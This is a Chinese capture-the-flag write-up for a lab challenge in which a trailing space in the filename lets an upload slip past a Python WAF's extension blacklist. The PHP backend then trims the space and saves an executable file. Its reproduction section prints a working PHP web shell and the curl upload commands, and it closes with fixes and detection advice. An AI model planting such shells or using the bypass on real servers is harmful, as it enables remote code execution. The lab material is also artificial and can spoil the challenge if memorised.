# WriteUp · 第 09 关 Folio CMS 反馈表单

> 设计说明与解题记录，不进题面。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（内容管理系统） |
| 关卡 | 09 反馈表单 |
| 栈 | PHP 8.3.35 / Apache 2.4.69 + Python 前置检查服务 |
| 镜像 | `upload-labs-next/folio-09-single:1`（单容器双进程） |
| 端口 | 容器前检 8000 → 宿主 127.0.0.1:18089；后端 80 不对外 |
| flag | `/flag`，容器内 444，root |
| 目录 | `systems/folio-cms/levels/09-feedback-singleContainer/` |

## 2. 环境与启动

本单镜像变体把原 `waf` 与 `app` 两个服务合并进同一容器：入口进程监听 8000，内部 Apache 监听 127.0.0.1:80。构建上下文仍为 `systems/folio-cms`。

```bash
cd systems/folio-cms/levels/09-feedback-singleContainer
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:18089/healthz.php
bash checks/solve.sh
```

同一容器内两个进程：`platform-entrypoint` 拉起后台 `folio-entrypoint`（PHP/Apache，反馈业务，监听 127.0.0.1:80），再前台运行 `waf.py`（Python 3.12，前置检查 + 反向代理，监听 0.0.0.0:8000）。只有 8000 发布到宿主，Apache 不对容器外暴露。

## 3. 业务链路

1. `/index.php` 显示反馈表单与工单列表。
2. 提交后 `waf` 从 multipart 的 `Content-Disposition` 里取 `filename`，按扩展名黑名单判断。
3. 通过后请求原样转发到 `app` 的 `/feedback.php`。
4. 后端 `trim(basename($_FILES['attachment']['name']))` 后保存到 `uploads/`，写入工单 JSON。
5. 工单列表链接到 `/uploads/<文件名>`。

## 4. 相关源码

`waf.py`：

```python
m = re.search(rb'filename="([^"]*)"', body)
name = m.group(1).decode("utf-8", "replace")
ext = name.rsplit(".", 1)[-1].lower() if "." in name else ""
return ext in BLOCKED
```

`src/feedback.php`：

```php
$name = trim(basename((string)$file['name']));
...
move_uploaded_file($file['tmp_name'], $dir . '/' . $name);
```

## 5. 根因

前置检查把 `filename` 的最后一个点之后全部当作扩展名，`notice.php ` 的扩展名是 `php `（带空格），不在黑名单；后端 `trim()` 去掉尾部空白后得到 `notice.php`，Apache 按 PHP 处理。

一句话：**两个组件对同一个文件名做了不同的规范化，前置检查判断的对象与后端最终落盘的对象不是同一个字符串。**

## 6. 复现步骤

### 6.1 正常反馈

```bash
curl -i -F "subject=页面显示异常" -F "contact=ops@example.test" \
  -F "message=移动端错位" \
  -F "attachment=@site-photo.png;filename=site-photo.png" \
  http://127.0.0.1:18089/feedback.php
# 302 → /index.php?sent=1001
```

### 6.2 尾随空格

```bash
cat > notice.php <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F "subject=附件" -F "contact=x" -F "message=y" \
  -F "attachment=@notice.php;filename=notice.php " \
  http://127.0.0.1:18089/feedback.php
# 302

curl -sS 'http://127.0.0.1:18089/uploads/notice.php?c=cat%20/flag'
# RCE:flag{...}
```

### 6.3 反例

`filename=blocked.php`（无空格）被前检直接 403，后端没有收到请求，`/uploads/blocked.php` 为 404。

## 7. flag 获取与验证

`/uploads/notice.php?c=cat%20/flag` 输出 `RCE:flag{...}`。测试同时覆盖前置检查拦截、工单记录、无剧透与重置。

## 8. 修复建议

1. 前后端使用**同一套规范化**：对文件名做 Unicode 归一化、去首尾空白、去尾点，再取扩展名。
2. 前检不要自己解析 multipart；用与后端一致的解析库，或让后端统一做安全判定。
3. 后端按白名单重新生成保存名，禁止 `trim()` 后再沿用原名落盘。
4. 上传目录关闭脚本处理器。
5. 对检查结果记录原始文件名与规范化后的文件名，便于审计差异。

## 9. 与真实来源的差异声明

- 机制参考 OWASP CRS 的 CVE-2026-33691（报告与 `docs/reference/cve/CVE-2026-33691.json`）：前置规则与后端对尾部空白的处理不一致。
- 本关用 30 行的 Python 前置检查服务模拟 WAF，不声称是 CRS/Coraza/ModSecurity 的真实规则或复现；差异是「模拟同一类解析分歧」，不是某个 CVE 的二进制复现。
- 现实中前置组件可能是 Nginx + ModSecurity、云 WAF 或 API 网关；本关固定为 Python 服务，便于观察两端日志与请求体。
- Folio 是虚构 CMS，界面按 WordPress 后台信息架构自建。

## 10. 检测与防御视角

对比前置检查日志与后端落盘日志中的文件名；对同一请求分别记录原始字节、解码结果与规范化结果；在 WAF 规则中同时匹配去空白后的扩展名。
